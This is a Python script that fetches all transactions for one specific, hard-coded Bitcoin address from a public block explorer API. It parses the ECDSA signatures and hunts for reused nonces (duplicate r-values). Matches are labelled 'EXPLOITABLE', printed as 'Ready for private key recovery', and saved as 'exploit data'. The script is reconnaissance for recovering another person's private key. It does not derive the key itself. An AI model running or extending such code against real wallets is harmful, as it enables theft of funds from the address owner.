#!/usr/bin/env python3
"""
FETCH ALL 37 TRANSACTIONS - COMPLETE EXHAUSTIVE ANALYSIS
Analyzes EVERY transaction for the target address
"""

import requests
import json
import time
from collections import Counter

TARGET_ADDRESS = "1NNC1yzan2AMwEhUQD6UR3zeMcHVudUfDN"
BLOCKSTREAM_API = "https://blockstream.info/api"
SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141

def parse_der_signature(der_bytes):
    """Parse (r, s) from DER signature"""
    try:
        data = der_bytes
        idx = 0
        while idx < len(data) and data[idx] != 0x30:
            idx += 1
        if idx >= len(data):
            return None

        data = data[idx:]
        if len(data) < 4 or data[0] != 0x30 or data[2] != 0x02:
            return None

        r_len = data[3]
        if r_len > 33 or 4 + r_len > len(data):
            return None
        r = int.from_bytes(data[4:4 + r_len], 'big')

        s_pos = 4 + r_len
        if s_pos + 2 > len(data) or data[s_pos] != 0x02:
            return None
        s_len = data[s_pos + 1]
        if s_len > 33 or s_pos + 2 + s_len > len(data):
            return None
        s = int.from_bytes(data[s_pos + 2:s_pos + 2 + s_len], 'big')

        if s > SECP256K1_N // 2:
            s = SECP256K1_N - s

        if 1 < r < SECP256K1_N and 1 < s < SECP256K1_N:
            return r, s
    except:
        pass
    return None

def extract_signatures(raw_hex):
    """Extract all signatures from raw hex"""
    signatures = []
    try:
        data = bytes.fromhex(raw_hex.strip())
    except:
        return signatures

    i = 0
    while i < len(data) - 10:
        if data[i] == 0x30:
            result = parse_der_signature(data[i:min(i+150, len(data))])
            if result:
                r, s = result
                duplicate = any(sig['r'] == r and sig['s'] == s for sig in signatures)
                if not duplicate:
                    signatures.append({'r': r, 's': s})
                    i += 70
                    continue
        i += 1
    return signatures

print("=" * 80)
print("EXHAUSTIVE ANALYSIS - ALL 37 TRANSACTIONS")
print("=" * 80)
print(f"Target: {TARGET_ADDRESS}")
print("=" * 80)

# Step 1: Fetch ALL transaction IDs for the address
print("\nStep 1: Fetching complete transaction list...")
all_txids = []

# Blockstream uses pagination for addresses with many TXs
last_seen_txid = None
while True:
    url = f"{BLOCKSTREAM_API}/address/{TARGET_ADDRESS}/txs"
    if last_seen_txid:
        url += f"/chain/{last_seen_txid}"

    time.sleep(0.5)
    response = requests.get(url)
    if response.status_code != 200:
        print(f"✗ Failed to fetch TXs: HTTP {response.status_code}")
        break

    txs = response.json()
    if not txs:
        break

    for tx in txs:
        all_txids.append(tx['txid'])

    print(f"  Fetched {len(txs)} transactions (total: {len(all_txids)})")

    if len(txs) < 25:  # Blockstream returns 25 per page
        break

    last_seen_txid = txs[-1]['txid']

print(f"\n✓ Found {len(all_txids)} total transactions")

# Step 2: Analyze each transaction
print("\n" + "=" * 80)
print("Step 2: Extracting signatures from ALL transactions")
print("=" * 80)

all_signatures = []
failed_txs = []

for idx, txid in enumerate(all_txids, 1):
    print(f"\n[{idx}/{len(all_txids)}] {txid}")

    # Fetch transaction metadata
    time.sleep(0.3)
    response = requests.get(f"{BLOCKSTREAM_API}/tx/{txid}")
    if response.status_code != 200:
        print(f"  ✗ Failed to fetch metadata: HTTP {response.status_code}")
        failed_txs.append(txid)
        continue

    tx_data = response.json()
    n_inputs = len(tx_data.get('vin', []))
    n_outputs = len(tx_data.get('vout', []))
    print(f"  Inputs: {n_inputs}, Outputs: {n_outputs}")

    # Fetch raw hex
    time.sleep(0.3)
    hex_response = requests.get(f"{BLOCKSTREAM_API}/tx/{txid}/hex")
    if hex_response.status_code != 200:
        print(f"  ✗ Failed to fetch hex: HTTP {hex_response.status_code}")
        failed_txs.append(txid)
        continue

    raw_hex = hex_response.text.strip()

    # Extract signatures
    sigs = extract_signatures(raw_hex)
    print(f"  ✓ Extracted {len(sigs)} signatures")

    for sig in sigs:
        sig['txid'] = txid
        all_signatures.append(sig)

print("\n" + "=" * 80)
print("NONCE REUSE ANALYSIS - COMPLETE DATASET")
print("=" * 80)

print(f"\nTransactions analyzed: {len(all_txids) - len(failed_txs)}/{len(all_txids)}")
print(f"Total signatures extracted: {len(all_signatures)}")

# Analyze for nonce reuse
r_values = [sig['r'] for sig in all_signatures]
r_counter = Counter(r_values)
duplicates = {r: count for r, count in r_counter.items() if count > 1}

print(f"Unique r-values: {len(set(r_values))}")
print(f"Duplicate r-values (NONCE REUSE): {len(duplicates)}")

if duplicates:
    print("\n" + "🎯" * 40)
    print("NONCE REUSE DETECTED - WALLET IS VULNERABLE!")
    print("🎯" * 40)

    for i, (r, count) in enumerate(list(duplicates.items())[:20], 1):
        print(f"\n[{i}] r = {hex(r)}")
        print(f"    Appears {count} times")

        # Get signatures with this r
        sigs_with_r = [s for s in all_signatures if s['r'] == r]

        # Show which transactions
        txids = list(set(s['txid'] for s in sigs_with_r))
        print(f"    Found in {len(txids)} transaction(s):")
        for txid in txids[:5]:
            print(f"      - {txid}")

        # Check if exploitable
        s_values = [s['s'] for s in sigs_with_r]
        unique_s = len(set(s_values))
        if unique_s > 1:
            print(f"    ✓ EXPLOITABLE! ({unique_s} different s values)")
            # Show first two for exploitation
            if len(sigs_with_r) >= 2:
                print(f"\n    Ready for private key recovery:")
                print(f"      Signature 1: r={hex(sigs_with_r[0]['r'])}, s={hex(sigs_with_r[0]['s'])}")
                print(f"                   TX: {sigs_with_r[0]['txid']}")
                print(f"      Signature 2: r={hex(sigs_with_r[1]['r'])}, s={hex(sigs_with_r[1]['s'])}")
                print(f"                   TX: {sigs_with_r[1]['txid']}")
        else:
            print(f"    ✗ Not exploitable (same s value)")

    # Save results
    exploit_data = {
        'target_address': TARGET_ADDRESS,
        'total_transactions': len(all_txids),
        'analyzed_transactions': len(all_txids) - len(failed_txs),
        'total_signatures': len(all_signatures),
        'unique_r_values': len(set(r_values)),
        'duplicate_r_count': len(duplicates),
        'VULNERABLE': True,
        'duplicates': [
            {
                'r': hex(r),
                'count': count,
                'exploitable': len(set(s['s'] for s in all_signatures if s['r'] == r)) > 1,
                'signatures': [
                    {
                        'r': hex(s['r']),
                        's': hex(s['s']),
                        'txid': s['txid']
                    }
                    for s in all_signatures if s['r'] == r
                ]
            }
            for r, count in list(duplicates.items())
        ]
    }

    with open('COMPLETE_NONCE_REUSE_ANALYSIS.json', 'w') as f:
        json.dump(exploit_data, f, indent=2)

    print("\n✓ Complete exploit data saved to: COMPLETE_NONCE_REUSE_ANALYSIS.json")

else:
    print("\n✗ No nonce reuse found across ALL transactions")
    print("   Wallet appears secure with proper nonce generation")

if failed_txs:
    print(f"\n⚠ Warning: {len(failed_txs)} transactions failed to fetch")
    for txid in failed_txs[:5]:
        print(f"  - {txid}")

print("\n" + "=" * 80)
print("ANALYSIS COMPLETE")
print("=" * 80)
